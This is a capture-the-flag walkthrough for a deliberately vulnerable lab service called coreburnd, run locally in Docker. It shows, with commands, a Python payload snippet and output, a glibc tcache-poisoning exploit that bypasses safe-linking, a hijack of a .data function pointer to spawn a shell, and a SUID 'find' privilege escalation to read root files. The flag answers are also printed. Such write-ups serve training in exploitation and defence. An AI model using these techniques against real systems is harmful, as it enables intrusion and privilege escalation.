# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -f docker/Dockerfile .`, running it with a test
`CTF_SECRET`, and solving each flag against that live container. No
flag below was read off disk as a shortcut -- each was obtained via
the technique described, and the exact output shown here is what the
service actually returned.

## Before you start

Build and run the box:

```
docker build -t coreburnd-legendary -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 7607:7607 -p 7707:7707 coreburnd-legendary
```

Port 7607 is `coreburnd` (`HELP`, `ALLOC <idx> <size>`,
`WRITE <idx> <len>\n<data>`, `FREE <idx>`, `LEAK <idx>`, `STAT`,
`DISPATCH`, managing up to 4 heap "note" slots). Port 7707 serves the
compiled binary over plain HTTP. Full RELRO is new this tier on top
of NX + canary + PIE -- it locks the GOT hard, which matters not at
all here since the target is an ordinary writable `.data` function
pointer, never the GOT.

## Flag 1 -- recon

```
$ nc 127.0.0.1 7607
=== FENWICK SYSTEMS coreburnd (legendary/tcachepoison build) ===
Recon flag: HLC{5a901bdae3}
NX + canary + PIE + full RELRO on this build. Challenge binary:
GET /coreburnd on the file port.
Commands: HELP, ALLOC <idx> <size>, WRITE <idx> <len>\n<data>,
FREE <idx>, LEAK <idx>, STAT, DISPATCH
```

## Flag 2 -- embedded build tag

```
$ curl -s -o coreburnd http://127.0.0.1:7707/coreburnd
$ strings coreburnd | grep HLC
DBG_BUILD=HLC{1b2d413407}
```

## Flag 3 -- poison the tcache into returning &g_dispatch

`WRITE` never checks whether a slot has already been `FREE`d. A freed
64-byte chunk's own memory still holds glibc's tcache bookkeeping (the
safe-linking-encoded `next`/`key` fields), and writing into it edits
that bookkeeping directly -- this is a textbook tcache-poisoning
primitive.

```
$ ALLOC 0 64
ok
$ FREE 0
ok
$ LEAK 0
slot 0 address: 0x5af7c0038540
$ STAT
dispatch=0x5af7beaf261a
```

`LEAK` hands back the freed chunk's own heap address (needed to
compute safe-linking's XOR mask), and `STAT` hands back `g_dispatch`'s
current PIE-relative value -- both honest, deliberately-provided
leaks, same shape as earlier tiers' recon commands. From the leaked
`dispatch` value and its known static offset: `pie_base =
0x5af7beaf1000`, `g_dispatch = 0x5af7beaf60c0`, `win_shell =
0x5af7beaf265f`.

Safe-linking encodes the freed chunk's `next` pointer as
`(chunk_addr >> 12) ^ target`. Forge it to point at `g_dispatch`
itself (16-byte aligned, so it lines up as a valid tcache target), and
write it into the freed chunk:

```python
poisoned_fd = (0x5af7c0038540 >> 12) ^ 0x5af7beaf60c0
payload = struct.pack("<Q", poisoned_fd) + b"\x00"*8
# send: WRITE 0 16\n<payload>
```

The tcache's free list now has two entries: the original chunk, then
the forged `&g_dispatch` target right after it. The first `ALLOC`
pops the original chunk back out (harmless); the second pops the
*forged* address -- `malloc()` handing back memory that's actually
`g_dispatch` itself:

```
$ ALLOC 1 64
ok
$ ALLOC 2 64
ok
CHECKPOINT: allocation landed on g_dispatch itself. Flag 3: HLC{d920460aeb}
```

## Flag 4 through Flag 10 -- hijack the dispatch pointer, then root

Slot 2 is now a "chunk" that's really `g_dispatch`'s own memory. A
`WRITE` into it is a write straight to the dispatch function pointer:

```
$ send: WRITE 2 8\n<win_shell_addr packed as 8 bytes LE>
ok

$ DISPATCH
WIN: g_dispatch hijacked via tcache poisoning. Flag 4: HLC{2d07fa0329}
Spawning a shell on this connection...
/bin/sh: 0: can't access tty; job control turned off

$ id
uid=1000(svc_coreburn) gid=1000(svc_coreburn) groups=1000(svc_coreburn)

$ cat /home/svc_coreburn/user.txt
HLC{b4b2f390b6}                                                   # Flag 5

$ cat /home/svc_coreburn/notes.txt
Fenwick field-logging box, decommission list item #50:

- coreburnd on this unit has NX + canary + PIE + full RELRO now.
  Full RELRO locks the GOT -- it was never going to stop a write
  aimed at an ordinary .data function pointer instead.
- WRITE never checks whether a slot has already been FREEd. A freed
  slot's own memory still holds glibc's tcache bookkeeping; write
  into it and you're editing the allocator's own free list.
- Ops left 'find' SUID root on this unit years ago for a log-rotation
  script that's since been retired. Never got cleaned up.

Flag 6: HLC{76b76e0cd5}
```

Same SUID-`find` privesc every tier in this ladder has shipped with
so far:

```
$ find /root -name .suid_find_token -exec cat {} \;
Flag 7 (you found the SUID bit on /usr/bin/find -- now use it): HLC{1b735f398f}

$ find /root -name escalated.txt -exec cat {} \;
Flag 8: HLC{a9983c6c39}

$ find /root -name audit_notes.txt -exec cat {} \;
Fenwick Systems coreburnd audit, unit 7 of 8. Full RELRO landed this
cycle on top of NX, canary, and PIE. It locks the GOT down hard and
does nothing at all for a plain writable function pointer living in
.data. WRITE still doesn't check whether a slot was freed first.
Someone will fix that. Someone always says that.

Flag 9: HLC{6ae0df243b}

$ find /root -name root.txt -exec cat {} \;
HLC{81475d39b0}                                                   # Flag 10
```
